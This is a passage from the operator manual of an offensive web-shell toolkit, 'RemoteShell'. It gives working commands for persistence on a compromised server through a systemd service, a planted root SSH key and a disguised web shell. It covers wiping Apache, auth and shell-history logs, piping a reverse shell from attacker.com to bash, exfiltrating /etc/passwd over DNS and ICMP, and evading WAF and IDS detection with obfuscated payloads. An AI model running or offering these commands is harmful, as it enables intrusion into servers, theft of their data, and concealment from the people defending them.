remoteshell> file_ops write /etc/systemd/system/backup.service "[Unit]\nDescription=Backup\n[Service]\nExecStart=/usr/bin/php /var/www/html/shell.php\n[Install]\nWantedBy=multi-user.target"
remoteshell> system_ops exec "systemctl enable backup.service"
remoteshell> system_ops exec "systemctl start backup.service"
```

**SSH key installation**
```
remoteshell> system_ops exec "mkdir -p /root/.ssh"
remoteshell> system_ops exec "echo 'ssh-rsa AAAAB3...' >> /root/.ssh/authorized_keys"
remoteshell> system_ops exec "chmod 600 /root/.ssh/authorized_keys"
```

**Web shell in temp directory**
```
remoteshell> file_ops upload ./persistent.php /dev/shm/.config.php
remoteshell> system_ops exec "ln -s /dev/shm/.config.php /var/www/html/favicon.php"
```

### Scenario: Log Cleaning

**Clear web server logs**
```
remoteshell> audit_ops log /var/log/apache2/access.log --grep "shell.php"
remoteshell> system_ops exec "sed -i '/shell.php/d' /var/log/apache2/access.log"
```

**Clear auth logs**
```
remoteshell> system_ops exec "echo > /var/log/auth.log"
remoteshell> system_ops exec "echo > /var/log/wtmp"
remoteshell> system_ops exec "echo > /var/log/lastlog"
```

**Clear command history**
```
remoteshell> system_ops exec "history -c"
remoteshell> system_ops exec "echo > ~/.bash_history"
remoteshell> system_ops exec "unset HISTFILE"
```

**Clear specific entries**
```
remoteshell> system_ops exec "sed -i '/malicious-command/d' /var/log/syslog"
```

### Scenario: Firewall Bypass

**Reverse shell through HTTP**
```bash
# Generate reverse shell
python3 generate_multi.py -l bash -t reverse -o rev.sh --lhost attacker.com --lport 443

# Setup listener
nc -lvnp 443

# Execute via web shell
remoteshell> system_ops exec "curl http://attacker.com/rev.sh | bash"
```

**DNS tunneling**
```
remoteshell> network_ops resolve "data.$(cat /etc/passwd | base64).attacker.com"
```

**ICMP exfiltration**
```
remoteshell> system_ops exec "ping -c 1 -p $(echo 'data' | xxd -p) attacker.com"
```

---

## Troubleshooting Operations

### Connection Issues

**Problem: Connection timeout**
```bash
# Increase timeout
python3 remoteshell.py http://target.com/shell.php --timeout 30

# Test connectivity
curl http://target.com/shell.php
```

**Problem: SSL certificate errors**
```bash
# Disable SSL verification (use cautiously)
python3 remoteshell.py https://target.com/shell.php --no-verify
```

**Problem: Proxy blocking**
```bash
# Use different proxy
python3 remoteshell.py http://target.com/shell.php --proxy http://other-proxy:8080

# Try SOCKS proxy
python3 remoteshell.py http://target.com/shell.php --proxy socks5://proxy:1080
```

### Encryption Issues

**Problem: Decryption failed**
```
# Verify password matches
python3 remoteshell.py http://target.com/enc.php --encryption aes-gcm -p "CorrectPassword"

# Try different encryption method
python3 remoteshell.py http://target.com/enc.php --encryption aes-cbc -p "password"

# Test crypto library
python3 -c "from lib.crypto_utils import _self_test; _self_test()"
```

**Problem: Missing cryptography module**
```bash
# Install cryptography
pip3 install cryptography

# Or install all requirements
pip3 install -r requirements.txt
```

### Shell Not Responding

**Problem: No output from commands**
```
# Test basic command
remoteshell> whoami

# Try with explicit path
remoteshell> /usr/bin/whoami

# Check if shell is working
remoteshell> echo test

# Enable verbose mode
python3 remoteshell.py http://target.com/shell.php --verbose
```

**Problem: Command syntax errors**
```
# Escape special characters
remoteshell> echo "test\"quote"

# Use single quotes for complex commands
remoteshell> sh -c 'echo $PATH'

# For pipes and redirects
remoteshell> sh -c "ls -la | grep .php"
```

### Module Issues

**Problem: Module not found**
```
# List available modules
remoteshell> modules

# Check module spelling
remoteshell> file_ops help

# Verify shell supports modules
# Regenerate with modules
python3 generate_multi.py -l php -t module -o shell.php --modules file_ops,system_ops
```

**Problem: Module command fails**
```
# Check command syntax
remoteshell> file_ops help
remoteshell> system_ops help

# Use explicit paths
remoteshell> file_ops read /full/path/to/file

# Check permissions
remoteshell> whoami
remoteshell> ls -la /target/directory
```

### Performance Issues

**Problem: Slow response**
```bash
# Reduce timeout
python3 remoteshell.py http://target.com/shell.php --timeout 5

# Use faster encoding
python3 remoteshell.py http://target.com/shell.php -e none

# Disable unnecessary features
python3 remoteshell.py http://target.com/shell.php --no-banner
```

**Problem: Large file transfer fails**
```
# Use chunked transfer
remoteshell> file_ops upload large.zip /tmp/large.zip --chunk-size 512

# Compress before transfer
remoteshell> system_ops exec "gzip /tmp/large.file"
remoteshell> file_ops download /tmp/large.file.gz ./large.file.gz
```

### Detection and Evasion

**Problem: WAF blocking requests**
```bash
# Change User-Agent
python3 remoteshell.py http://target.com/shell.php --header "User-Agent: Mozilla/5.0"

# Use GET instead of POST
python3 remoteshell.py http://target.com/shell.php -m GET

# Enable encoding
python3 remoteshell.py http://target.com/shell.php -e base64

# Use custom parameter
python3 remoteshell.py http://target.com/shell.php --param "q"
```

**Problem: IDS detection**
```bash
# Use encryption
python3 remoteshell.py http://target.com/enc.php --encryption aes-gcm -p "pass"

# Generate with high obfuscation
python3 generate_multi.py -l php -t web -o shell.php --obfuscation 3

# Use different shell type
python3 generate_multi.py -l php -t module -o shell.php
```

### File Permission Issues

**Problem: Cannot write file**
```
# Check permissions
remoteshell> ls -la /target/directory

# Write to temp directory
remoteshell> file_ops write /tmp/test.txt "content"

# Use different location
remoteshell> file_ops write /var/tmp/test.txt "content"

# Escalate privileges first
remoteshell> sudo sh -c "echo content > /protected/file"
```

**Problem: Cannot execute file**
```
# Check if executable
remoteshell> ls -la /tmp/script.sh

# Add execute permission
remoteshell> chmod +x /tmp/script.sh

# Execute with interpreter
remoteshell> bash /tmp/script.sh
remoteshell> python3 /tmp/script.py
```

### SQL Connection Issues

**Problem: Cannot connect to database**
```
# Verify credentials
remoteshell> sql_ops connect mysql://root:password@localhost/mysql

# Try localhost vs 127.0.0.1
remoteshell> sql_ops connect mysql://user:pass@127.0.0.1/dbname

# Check if MySQL is running
remoteshell> system_ops ps mysql
remoteshell> system_ops service mysql status

# Test with command line
remoteshell> system_ops exec "mysql -u root -ppassword -e 'SELECT 1'"
```

**Problem: Query execution fails**
```
# Check SQL syntax
remoteshell> sql_ops query "SELECT VERSION()"

# Escape quotes properly
remoteshell> sql_ops query "SELECT * FROM users WHERE name = 'O\\'Brien'"

# Use parameterized queries
remoteshell> sql_ops query "SELECT * FROM users WHERE id = ?" 123
```

### Debugging Commands

**Enable verbose output**
```bash
python3 remoteshell.py http://target.com/shell.php --verbose
```

**Test shell manually**
```bash
# Test with curl
curl -X POST -d "cmd=whoami" http://target.com/shell.php

# Test with browser
http://target.com/shell.php?cmd=whoami
```

**Check server logs**
```
remoteshell> audit_ops log /var/log/apache2/error.log 50
remoteshell> audit_ops log /var/log/php_errors.log 50
```

**Verify shell integrity**
```
remoteshell> audit_ops hash /var/www/html/shell.php
```

---

## Quick Reference

### Common Command Patterns

```
# File operations
file_ops list <directory> [pattern]
file_ops read <file> [line-range]
file_ops write <file> <content>
file_ops upload <local> <remote>
file_ops download <remote> <local>
file_ops delete <file>
file_ops copy <source> <dest>
file_ops move <source> <dest>

# System operations
system_ops info
system_ops whoami
system_ops env [variable]
system_ops ps [filter]
system_ops kill <pid>
system_ops exec <command>
system_ops service <name> <action>

# Network operations
network_ops scan <target> [ports]
network_ops service <host> <port>
network_ops ifconfig
network_ops ping <host>
network_ops traceroute <host>
network_ops download <url> <dest>

# SQL operations
sql_ops connect <connection-string>
sql_ops query <sql> [params...]
sql_ops databases
sql_ops tables
sql_ops describe <table>
sql_ops export <table|query> <file>

# Audit operations
audit_ops history [count]
audit_ops log <file> [lines]
audit_ops hash <file>
audit_ops auth [--failed|--success]
```

### Generation Quick Reference

```bash
# Basic shells
php:       generate_multi.py -l php -t web -o shell.php
aspx:      generate_multi.py -l aspx -t web -o shell.aspx
jsp:       generate_multi.py -l jsp -t web -o shell.jsp

# Reverse shells
bash:      generate_multi.py -l bash -t reverse -o rev.sh --lhost IP --lport PORT
python:    generate_multi.py -l python -t reverse -o rev.py --lhost IP --lport PORT

# Encrypted shells
encrypted: generate_multi.py -l php -t encrypted -o enc.php -p PASSWORD

# Module shells
modules:   generate_multi.py -l php -t module -o mod.php --modules file_ops,system_ops

# Obfuscated shells
obf1:      generate_multi.py -l php -t web -o shell.php --obfuscation 1
obf2:      generate_multi.py -l php -t web -o shell.php --obfuscation 2
obf3:      generate_multi.py -l php -t web -o shell.php --obfuscation 3
```

### Connection Quick Reference

```bash
# Basic connection
remoteshell.py http://target/shell.php

# With custom parameter
remoteshell.py http://target/shell.php --param q

# With encoding
remoteshell.py http://target/shell.php -e base64

# With encryption
remoteshell.py http://target/enc.php --encryption aes-gcm -p PASSWORD

# With proxy
remoteshell.py http://target/shell.php --proxy http://proxy:8080

# GET method
remoteshell.py http://target/shell.php -m GET
```

---

**Document Version:** 1.0  
**Last Updated:** 2025-11-07  
**Compatible With:** RemoteShell v2.0+

